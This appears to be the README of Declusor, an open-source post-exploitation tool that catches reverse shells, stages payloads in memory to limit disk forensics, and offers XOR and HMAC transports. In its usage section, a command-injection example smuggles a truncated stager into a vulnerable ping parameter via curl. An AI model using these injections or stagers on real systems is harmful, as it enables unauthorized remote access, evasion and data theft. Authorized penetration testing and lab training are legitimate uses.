<div align="center">

  <h1>Declusor</h1>

  <p>
    <strong>Catch, stabilize, and orchestrate reverse shells with zero friction. Designed for post-exploitation with single-socket in-memory staging, framed execution streams, and an autonomous plugin architecture.</strong>
  </p>

  <p>
    <a href="https://github.com/othonhugo/declusor/actions/workflows/ci.yml"><img src="https://github.com/othonhugo/declusor/actions/workflows/ci.yml/badge.svg" alt="CI Pipeline"></a>
    <a href="LICENSE"><img src="https://img.shields.io/badge/license-MIT-blue.svg" alt="License: MIT"></a>
    <a href="https://www.python.org/"><img src="https://img.shields.io/badge/python-3.12%2B-blue.svg" alt="Python 3.12+"></a>
    <a href="https://mypy.readthedocs.io/"><img src="https://img.shields.io/badge/typing-strict-brightgreen.svg" alt="Typing: Strict"></a>
    <a href="https://docs.astral.sh/ruff/"><img src="https://img.shields.io/badge/code%20style-ruff-orange.svg" alt="Code Style: Ruff"></a>
  </p>

  <p>
    <a href="#why-declusor">Why Declusor</a> •
    <a href="#see-it-in-action">Demo</a> •
    <a href="#key-capabilities">Capabilities</a> •
    <a href="#getting-started">Quickstart</a> •
    <a href="#real-world-workflow-examples">Usage</a> •
    <a href="#extensible-plugin-ecosystem">Plugins</a> •
    <a href="#architectural-highlights">Architecture</a> •
    <a href="#contributing--quality-gates">Contributing</a>
  </p>

</div>

> [!WARNING]
> **Legal Disclaimer**: Declusor is intended solely for educational purposes and authorized security research. The authors assume no liability for misuse. Executing this software against systems without explicit, prior written authorization is strictly prohibited.

## Why Declusor?

Catching a reverse shell during a penetration test, CTF, or security assessment shouldn't feel like walking a tightrope:

- **Netcat is a little too minimal**: You get your shell, hit `Ctrl+C` by accident, and suddenly you're back to Googling PTY one-liners, running `stty raw -echo`, and hoping your next binary transfer doesn't eat the connection.
- **Many C2 frameworks are a bit much**: Sometimes you just want to catch a shell and run `id`. You don't need twelve containers, a database, and a team server for that.
- **Raw sockets don't handle drama well**: A few lines of socket code work great — until the connection drops, binary data shows up, or the shell does something you didn't expect.

### Declusor solves this with quiet elegance

It keeps the zero-infrastructure, instant startup of a standard netcat listener while wrapping the session in a structured, framed transport protocol.

It generates purpose-built stagers, negotiates an in-memory handshake with explicit acknowledgments, and provides a readline-powered REPL on top. The result is a session that doesn't require manual PTY gymnastics or leave you debugging socket desynchronization when things get messy — all from a single lightweight command.

## See It in Action

<p align="center">
  <img src="docs/assets/demo.gif" alt="Declusor Interactive Demo" width="900" onerror="this.onerror=null;this.src='https://i.imgur.com/Wsw2l90.gif';"/>
  <br>
  <em>From listener startup to remote execution in seconds: Catching a reverse shell, navigating with tab-completion, and staging modules in-memory.</em>
</p>

When an operator launches Declusor, the entire engagement workflow is automated:

<div align="center">

| Step | Phase                 | Operator Experience                            | Target Impact                         |
| ---: | :-------------------- | :--------------------------------------------- | :------------------------------------ |
|    1 | Listener Launch       | Single CLI command (`declusor 127.0.0.1 4444`) | Prints pre-formatted stager one-liner |
|    2 | Session Establishment | Automatic connection detection & handshake     | Zero manual PTY stabilization needed  |
|    3 | Command Dispatch      | Framed streaming with tab-completion           | Output streamed back chunk-by-chunk   |
|    4 | Post-Exploitation     | In-memory module loading (`load ...`)          | Execution memory-resident; clean exit |

</div>

In other words, Declusor handles the operational details around the session rather than leaving them to the operator:

1. Starts the listener and immediately displays ready-to-inject launcher commands for the target environment.
2. Upon connection, the framework verifies the remote transport, transmits standard libraries in-memory, and negotiates framed communication with sentinel ACKs to prevent socket desynchronization.
3. Provides full command recall (`Up`/`Down`), history search (`Ctrl+R`), and tab-completion for remote executables and local paths.
4. Modules and post-exploitation scripts are staged directly into remote process memory, eliminating temporary files in `/tmp` and minimizing disk forensics.

## Real-World Workflow Examples

### 1. Start the Listener

Start Declusor by specifying your local listening IP and port:

```bash
# Default listener (uses native shell_socket client)
declusor 127.0.0.1 4444

# Select the cross-platform Python client
declusor 127.0.0.1 4444 --implant py_socket

# Load external custom implants or transports from operator directories
declusor 127.0.0.1 4444 --implant-dir ~/custom_implants --implant my_agent --transport-dir ~/custom_transports --transport my_wire

# Compose any compatible implant and transport (M x N)
declusor 127.0.0.1 4444 -i py_socket -t hmac --transport-key mysecret

# Inspect contextual options for the selected implant and transport
declusor -i py_socket -t hmac --help
```

On startup, Declusor initializes the listener and **prints the exact one-liner launcher command** to run on your target.

### 2. Built-in Implants & Transports

#### Implants (`-i` / `--implant`)

| Implant           | Flag              | Target OS             | Execution Mechanism                                                                                   |
| :---------------- | :---------------- | :-------------------- | :---------------------------------------------------------------------------------------------------- |
| **Shell Socket**  | `-i shell_socket` | Linux / POSIX (Bash 3.2+) | Native `/dev/tcp` file descriptor; ~85-95 byte micro-stager that bootstraps Stage 1 over the same socket |
| **Python Socket** | `-i py_socket`    | Linux, macOS, Windows (Python 3.6+) | In-memory `exec()` with persistent session scope & ~330-345 byte single-socket bootstrap loader |

#### Transports (`-t` / `--transport`)

| Transport    | Flag      | Target Runtimes      | Wire Behavior                                                                          |
| :----------- | :-------- | :------------------- | :------------------------------------------------------------------------------------- |
| **TCP**      | `-t tcp`  | `python`, `posix_sh` | Plain bidirectional TCP byte stream (default)                                          |
| **XOR**      | `-t xor`  | `python`             | Repeating-key symmetric XOR stream obfuscation (`--transport-key`)                     |
| **HMAC**     | `-t hmac` | `python`             | Mutual HMAC-SHA256 authenticated and length-framed stream over TCP (`--transport-key`) |

### 3. Launcher Delivery Options

Declusor features an extensible **single-socket stager micro-framework**. Operators can control how launchers are staged and delivered using global delivery flags:

```bash
# Print staged one-liner to terminal (default)
declusor 127.0.0.1 4444 -i shell_socket

# Copy launcher directly to system clipboard (clean terminal output; uses OSC 52 + OS clipboard)
declusor 127.0.0.1 4444 -i shell_socket -O clipboard

# Monolithic stageless client (embeds full payload without second-stage staging)
declusor 127.0.0.1 4444 -i shell_socket -K stageless

# Suppress launcher output (silent mode for headless automation and CI/CD)
declusor 127.0.0.1 4444 -i shell_socket -O silent

# Write launcher directly to an output file
declusor 127.0.0.1 4444 -i py_socket -O file:/tmp/stager.py
```

### 4. Interact with the Session

Once your target connects back, Declusor drops you into an interactive session:

`py_socket` exposes all official routes listed below; `shell_socket` exposes the same set except `eval`:

```text
[declusor] help
help     : Show available commands or detailed help for one command.
exit     : End the active session.
clear    : Clear the operator console output.
load     : Load a module on the remote client.
command  : Run a command on the remote client.
eval     : Evaluate code in the client runtime.
shell    : Start an interactive remote shell.
upload   : Upload a local file to the remote client.
download : Download a remote file from the target to the local host.
execute  : Execute a local script on the remote client.
info     : Show active session metadata.
```

#### Example: Running Commands

```text
[declusor] command 'id && uname -a'
uid=1000(dev) gid=1000(dev) groups=1000(dev),27(sudo)
Linux target-node 6.8.0-45-generic #45-Ubuntu SMP PREEMPT_DYNAMIC x86_64 GNU/Linux
```

#### Example: In-Memory Module Loading

```text
[declusor] load discovery/system.py

SYSTEM INFORMATION
------------------
OS: Linux 6.8.0-45-generic (#45-Ubuntu SMP PREEMPT_DYNAMIC)
Architecture: x86_64
Hostname: target-host
User: dev
```

## Practical Usage Examples

Declusor is purpose-built to turn unauthenticated Remote Code Execution (RCE) and Command Injection vulnerabilities into stable, feature-rich operator sessions.

### Web OS Command Injection

When testing an injection point in an HTTP query or form parameter (e.g., a vulnerable diagnostic `ping` or export function):

```http
POST /api/diagnostics/ping HTTP/1.1
Host: target.local
Content-Type: application/json

{"ip": "127.0.0.1; <STAGER_PAYLOAD>"}
```

**1. Start Declusor locally on your interface (e.g. copying launcher to clipboard)**

```bash
declusor 127.0.0.1 4444 --implant shell_socket -O clipboard
```

**2. Inject the ~85-character one-liner directly into the vulnerable parameter**

```bash
# Inject the compact stager directly via curl
curl -s -X POST https://target.example/api/diagnostics/ping \
    -H "Content-Type: application/json" -d '{"ip": "127.0.0.1; exec 3<>[...]"}'
```

**3. Upon connection, Declusor immediately transmits the Stage 1 client payload over the same established socket descriptor (FD 3). The client evaluates it in-memory, negotiates the framed session handshake, and opens the interactive REPL**

```console
[declusor]
```

## Key Capabilities

### Operator Console & Terminal Ergonomics

- **Command-Aware Readline REPL**: Interactive command loop with intelligent tab-completion dynamically scoped to active plugin assets (automatically discovering modules in `assets/modules/` for `load`) while preserving local filesystem navigation for `upload` and `execute`.
- **Persistent History & Navigation Safety**: Maintains cross-session command history and insulates the connection against drops caused by unhandled arrow keys or terminal escape sequences.
- **Real-Time Stream Delivery & Diagnostics**: Streams remote stdout/stderr chunks in real time, accompanied by dedicated diagnostic reporting, session metadata inspection (`info`), and ANSI console clearing (`clear`) via `IView`.

### Remote Execution & Payload Delivery Primitives

- **Framed Remote Command Dispatch (`command`)**: Executes individual commands on the remote target with framing sentinels that prevent socket desynchronization.
- **Diskless In-Memory Script Staging (`execute`)**: Streams local scripts directly into remote process memory, eliminating on-disk forensic artifacts in temporary directories.
- **Chunked Binary Staging & Uploads (`upload`)**: Transfers reconnaissance, enumeration, and privilege-escalation binaries via framed byte chunks.
- **Bounded Atomic File Downloads (`download`)**: Retrieves remote files into local storage via Base64-framed envelopes (`OK:<b64>` / `ERR:<reason>`) with a 64 MiB bilateral size ceiling, stream isolation, and atomic local persistence.
- **Directory-Isolated Modular Payloads (`load`)**: Stages and executes modular post-exploitation tasks directly from local module directories with strict argument boundaries.
- **Direct Interactive Shell Pass-Through (`shell`)**: Transitions from structured framed dispatch to an unconstrained, interactive shell session whenever raw terminal access is required.

### Extensible M × N Ecosystem (Implants × Transports)

- **Decoupled Transport Abstraction (`ITransport` & `ITransportExtension`)**: Separates wire protocols from implant runtimes. Built-in TCP primitives (`SocketTransport`, `TcpListener`) live in `declusor.transport`, while concrete wire protocols (`tcp`, `xor`, `hmac`) ship as autonomous packages under `plugins/transports/` and compose dynamically with any compatible implant.
- **Stream Fragmentation Immunity**: Egress and ingress cursors are tracked independently across stream layers, guaranteeing that arbitrary TCP packet segmentation never desynchronizes obfuscated or authenticated channels.
- **Four-Tier Dynamic Extension Discovery**: Discovers implants and transports across workspace built-ins (`plugins/implants/`, `plugins/transports/`), installed distribution packages (`declusor.implants` and `declusor.transports` entry points), user drop-in directories (`~/.declusor/implants/`, `~/.declusor/transports/`), and explicit CLI directories (`--implant-dir`, `--transport-dir`).
- **Capability-Based M × N Composition**: Implants declare their `target_runtime` (`python`, `posix_sh`), while transports declare `supported_target_runtimes` and render target-side connector code via `render_client_connector`, failing fast on incompatible combinations.
- **Contract-First Interface Isolation**: Enforces strict domain contracts (`IImplantExtension`, `ITransportExtension`, `IConnection`, `ITransport`) with isolated asset overlays for launchers, initialization libraries, and payloads.
- **Deterministic Conformance Test Suite**: Equips extension authors with `ImplantConformanceTestSuite`, `TransportConformanceTestSuite`, and typed test doubles (`MemoryTransport`, `DummyTransport`, `DummyImplant`, `DummyTransportExtension`) lazily loaded from `declusor.testing` (PEP 562) so production installs stay free of `pytest`.

## Getting Started

### Prerequisites

Declusor requires **Python 3.12+** and runs natively on Linux, macOS, and Windows. Package management requires **pip** or optionally—and recommended—[**uv**](https://github.com/astral-sh/uv) and **GNU Make** for fast and standardized workflows.

### Installation

Declusor and its built-in plugins are installed from the GitHub repository; they are not published on PyPI.

#### Option A: Install from GitHub with `uv` (Recommended)

Clone the repository, create its virtual environment, and install the CLI and built-in plugins:

```bash
git clone https://github.com/othonhugo/declusor.git
cd declusor
uv sync --no-default-groups
make install TARGET=implants
make install TARGET=transports
.venv/bin/declusor 127.0.0.1 4444
```

#### Option B: Install from GitHub with `pip`

```bash
git clone https://github.com/othonhugo/declusor.git
cd declusor

# Create and activate an isolated environment
python3 -m venv .venv && source .venv/bin/activate

# Install the CLI from the checkout and link its built-in implants and transports
python -m pip install -e .
make install TARGET=implants
make install TARGET=transports

# Start the CLI
declusor 127.0.0.1 4444
```

## Extensible Plugin Ecosystem

Declusor was architected from day one as an extensible engine. Implant plugins are fully autonomous packages with their own manifests, assets, and tests:

```text
plugins/implants/<implant_name>/
├── pyproject.toml                # Standalone package metadata & entry-point declaration
├── README.md                     # Documentation (## Modules and ## Design Principles)
├── PROTOCOL.md                   # Wire protocol and framing specification
├── src/declusor_<plugin_name>/   # Core implant, runtime, renderer, and connection implementation
│   ├── __init__.py               # Public exports (__all__ = ["<PluginClass>"])
│   ├── implant.py                # Implements IImplantExtension, IImplantRuntime, and IImplantProcessor
│   ├── connection.py             # Implements IConnection
│   └── renderer.py               # Implements IOperationRenderer
├── assets/                       # Bundled stagers and operational payloads
│   ├── launchers/                # Client bootstrap templates (e.g. client.sh, client.py)
│   ├── libraries/                # In-memory initialization libraries (sent during handshake)
│   └── modules/                  # On-demand capability modules organized by category
└── tests/                        # Dedicated unit & contract conformance test suite
    └── test_conformance.py       # Inherits from ImplantConformanceTestSuite
```

### Multi-Tier Dynamic Discovery

Declusor discovers plugins at runtime across four distinct source tiers in increasing precedence with zero hardcoded coupling:

1. **Built-in Extensions**: Shipped repository packages located in `plugins/implants/` and `plugins/transports/`.
2. **Python Entry Points**: Standard distribution packages registered via PEP 621 entry points (`[project.entry-points."declusor.implants"]` and `[project.entry-points."declusor.transports"]`).
3. **User Drop-in Directories**: Operator-local packages placed under `~/.declusor/implants/` and `~/.declusor/transports/`.
4. **Explicit CLI Directories**: Custom implant and transport directories loaded dynamically on the fly via `--implant-dir <path>` and `--transport-dir <path>`.

For complete packaging tutorials, asset overlay mechanics, and step-by-step guides, check out the [Plugins Overview](plugins/README.md), [Implants Guide](plugins/implants/README.md), and [Transports Guide](plugins/transports/README.md).

## Architectural Highlights

Declusor adheres to strict **Clean Architecture** and **Dependency Inversion** principles:

- **Downward Dependency Hierarchy**: Dependencies flow inward from composition roots (`main`, `app`) through application and infrastructure packages to foundational primitives (`config`, `util`), with pure domain contracts (`contract`) decoupled from concrete plugins.
- **Deterministic Contract-First Design**: Pure domain contracts with zero reflection probing (`hasattr`/`getattr`) or duck-typing. Dynamic plugin and route registries validate interface satisfaction through rigid validation barriers before registration.
- **Single-Socket Stager Bootstrap**: Transport-agnostic Stage 0 one-line micro-stagers open a plain TCP connection, receive the Stage 1 client (which embeds the active transport connector), and hand over the already-open socket/FD before wire wrapping and handshakes begin.
- **Embedded Transport Connector Templates**: All transport extensions (`plugins/transports/{tcp,xor,hmac}/`) externalize target-side connector templates into dedicated `templates/*.tmpl` files loaded via `importlib.resources`, eliminating hardcoded multi-line strings from Python source modules and embedding templates cleanly in built wheels.
- **Explicit Fail-Fast Dependency Injection**: `Application` and `create_terminal_application` require explicit dependencies (`implant_manager`, `transport_manager`, `launcher_renderer`, `router`, `view`, `input_source`, `session_runner`; `transport_listener` is optional), with defaults composed solely at the `main` composition root.
- **Dual-Channel Stream Isolation**: Physical separation of raw binary payloads (`sys.stdout.buffer`) from formatted console output (`sys.stdout`) guarantees zero stream corruption or terminal bleeding.
- **Open M × N Wire Transports**: Concrete wire protocols (`tcp`, `xor`, `hmac`, or third-party packages) implement `ITransportExtension` outside `src/declusor/`, keeping core, app, and main completely decoupled from concrete transports while injecting target-side connectors into compatible implants.
- **Fail-Fast Invariants**: Immutable Command DTOs validate parameters at the boundary, preventing invalid operations from propagating into transports.
- **Deterministic Flow Control**: Controllers return explicit lifecycle signals (`CONTINUE`, `TERMINATE`) rather than relying on control-flow exceptions.
- **Deterministic Test Boundaries**: Component tests use in-memory doubles; focused socket-adapter and native-client workflows use loopback connections with deterministic teardown.
- **Memory-Isolated Verification**: Unit, application E2E, implant, and transport suites run in isolated processes via `make test TARGET=declusor`, `make test TARGET=implants`, and `make test TARGET=transports`, under the configured Mypy strict profile.

For hands-on container training targets, see [Declusor Labs](labs/README.md). To understand how Implants and Transports negotiate M x N compatibility, see the [Compatibility Guide](docs/guides/compatibility.md). Read the complete architectural specification in [ARCHITECTURE.md](docs/ARCHITECTURE.md).

## Contributing & Quality Gates

Contributions from both humans and autonomous agents are warmly welcomed!

- **Getting Started**: Read [docs/CONTRIBUTING.md](docs/CONTRIBUTING.md) for the 5-minute quickstart, good first contribution ideas, and architectural invariants.
- **Building a Plugin**: Follow the [Creating a Plugin Guide](docs/guides/creating-a-plugin.md) or scaffold one immediately with `make new-implant NAME=<name>` / `make new-transport NAME=<name>`.
- **Documentation**: Browse the [Documentation Index](docs/README.md) and [Architecture Specification](docs/ARCHITECTURE.md).

All contributions must pass the verification gate with zero warnings or errors:

```bash
make install TARGET=all  # Install core, dev tools, and built-in plugins
make install-hooks       # Optional: enable local pre-commit checks
make check               # Runs formatting, lint, Mypy strict, invariants, mdlint, and tests
```

## License

This project is open-source software licensed under the [MIT License](LICENSE).
